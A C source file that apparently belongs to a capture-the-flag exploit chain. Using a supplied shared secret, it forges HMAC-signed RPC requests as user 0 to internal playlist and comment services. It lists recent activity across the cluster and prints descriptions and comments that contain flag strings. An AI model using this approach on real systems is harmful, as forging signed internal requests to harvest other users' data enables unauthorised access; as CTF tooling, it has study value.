// Minimal internal-RPC flag dumper used by the exploit chain. Speaks the
// same binary protocol as proto/ (HMAC-SHA256 framed), lists recent
// playlist activity and prints playlist descriptions / comments.
//
// Usage: rpc_dump <playlist_host> <playlist_port> <comment_host> <comment_port> <secret>
#include <arpa/inet.h>
#include <netdb.h>
#include <openssl/hmac.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>

#define MAGIC 0x41443150u
#define PROTO_VER 1
#define HDR_SIGNED 24
#define MAX_ACTIVITY 50
#define MAX_COMMENTS 64
#define BODY_LEN 256
#define DESC_LEN 512
#define TITLE_LEN 64

static uint8_t g_secret[256];
static size_t g_secret_len;

static void put_u16(uint8_t *p, uint16_t v) { memcpy(p, &v, 2); }
static void put_u32(uint8_t *p, uint32_t v) { memcpy(p, &v, 4); }
static void put_u64(uint8_t *p, uint64_t v) { memcpy(p, &v, 8); }
static uint64_t get_u64(const uint8_t *p) { uint64_t v; memcpy(&v, p, 8); return v; }
static uint16_t get_u16(const uint8_t *p) { uint16_t v; memcpy(&v, p, 2); return v; }
static uint32_t get_u32(const uint8_t *p) { uint32_t v; memcpy(&v, p, 4); return v; }

static int connect_to(const char *host, const char *port) {
    struct addrinfo hints, *res, *rp;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, port, &hints, &res) != 0) return -1;
    int fd = -1;
    for (rp = res; rp; rp = rp->ai_next) {
        fd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, rp->ai_addr, rp->ai_addrlen) == 0) break;
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    return fd;
}

static int read_full(int fd, void *buf, size_t n) {
    uint8_t *p = buf;
    while (n) {
        ssize_t r = read(fd, p, n);
        if (r <= 0) return -1;
        p += r;
        n -= (size_t)r;
    }
    return 0;
}

// returns 0 on success; response payload in out/out_len (malloc'd)
static int rpc_call(const char *host, const char *port, uint16_t service, uint16_t opcode,
                    const void *payload, uint32_t payload_len, uint8_t **out, uint32_t *out_len) {
    int fd = connect_to(host, port);
    if (fd < 0) return -1;

    uint8_t hdr[56];
    memset(hdr, 0, sizeof(hdr));
    put_u32(hdr + 0, MAGIC);
    put_u16(hdr + 4, PROTO_VER);
    put_u16(hdr + 6, service);
    put_u16(hdr + 8, opcode);
    put_u16(hdr + 10, 0);
    put_u32(hdr + 12, payload_len);
    put_u64(hdr + 16, 1);

    uint8_t *signed_buf = malloc(HDR_SIGNED + payload_len);
    memcpy(signed_buf, hdr, HDR_SIGNED);
    if (payload_len) memcpy(signed_buf + HDR_SIGNED, payload, payload_len);
    unsigned int maclen = 32;
    HMAC(EVP_sha256(), g_secret, (int)g_secret_len, signed_buf, HDR_SIGNED + payload_len,
         hdr + HDR_SIGNED, &maclen);
    free(signed_buf);

    if (write(fd, hdr, sizeof(hdr)) < 0) { close(fd); return -1; }
    if (payload_len && write(fd, payload, payload_len) < 0) { close(fd); return -1; }

    uint8_t rhdr[56];
    if (read_full(fd, rhdr, sizeof(rhdr)) != 0) { close(fd); return -1; }
    uint32_t plen = get_u32(rhdr + 12);
    uint8_t *rbuf = malloc(plen ? plen : 1);
    if (plen && read_full(fd, rbuf, plen) != 0) { free(rbuf); close(fd); return -1; }
    close(fd);
    *out = rbuf;
    *out_len = plen;
    return 0;
}

static void scan_text(const char *label, const char *data, size_t n) {
    // print if it looks like a flag / contains "FLAG" or "flag{"
    int interesting = 0;
    for (size_t i = 0; i + 4 < n; i++) {
        if (!strncmp(data + i, "FLAG", 4) || !strncmp(data + i, "flag", 4)) { interesting = 1; break; }
    }
    if (interesting) printf("[%s] %.*s\n", label, (int)n, data);
}

int main(int argc, char **argv) {
    if (argc != 6) {
        fprintf(stderr, "usage: %s playlist_host playlist_port comment_host comment_port secret\n", argv[0]);
        return 2;
    }
    const char *phost = argv[1], *pport = argv[2], *chost = argv[3], *cport = argv[4];
    g_secret_len = strlen(argv[5]);
    if (g_secret_len > sizeof(g_secret)) g_secret_len = sizeof(g_secret);
    memcpy(g_secret, argv[5], g_secret_len);

    // LIST_ACTIVITY(uid) -> recent playlist ids cluster-wide
    uint64_t uid = 0;
    uint8_t *resp = NULL;
    uint32_t rlen = 0;
    if (rpc_call(phost, pport, 3, 5, &uid, 8, &resp, &rlen) != 0 || rlen < 5) {
        fprintf(stderr, "LIST_ACTIVITY failed\n");
        return 1;
    }
    uint8_t status = resp[0];
    uint32_t count = get_u32(resp + 1);
    if (count > MAX_ACTIVITY) count = MAX_ACTIVITY;
    printf("[*] activity: status=%u count=%u\n", status, count);

    uint64_t ids[MAX_ACTIVITY];
    for (uint32_t i = 0; i < count; i++) ids[i] = get_u64(resp + 5 + 8 * i);
    free(resp);

    for (uint32_t i = 0; i < count; i++) {
        uint64_t pid = ids[i];
        uint8_t req[16];
        put_u64(req, 0);       // requester_uid
        put_u64(req + 8, pid); // playlist_id
        if (rpc_call(phost, pport, 3, 3, req, 16, &resp, &rlen) == 0 && rlen >= 1) {
            if (resp[0] == 0) {
                char title[TITLE_LEN + 1] = {0};
                char desc[DESC_LEN + 1] = {0};
                memcpy(title, resp + 1 + 8, TITLE_LEN);
                memcpy(desc, resp + 1 + 8 + TITLE_LEN, DESC_LEN);
                title[TITLE_LEN] = 0;
                desc[DESC_LEN] = 0;
                scan_text("playlist", desc, strnlen(desc, DESC_LEN));
            }
            free(resp);
        }

        uint8_t creq[16];
        put_u64(creq, 0);
        put_u64(creq + 8, pid);
        if (rpc_call(chost, cport, 4, 2, creq, 16, &resp, &rlen) == 0 && rlen >= 3) {
            uint16_t ccount = get_u16(resp + 1);
            size_t off = 3;
            for (uint16_t c = 0; c < ccount; c++) {
                if (off + 16 + BODY_LEN > rlen) break;
                char body[BODY_LEN + 1] = {0};
                memcpy(body, resp + off + 16, BODY_LEN);
                body[BODY_LEN] = 0;
                scan_text("comment", body, strnlen(body, BODY_LEN));
                off += 16 + BODY_LEN;
            }
            free(resp);
        }
    }
    return 0;
}
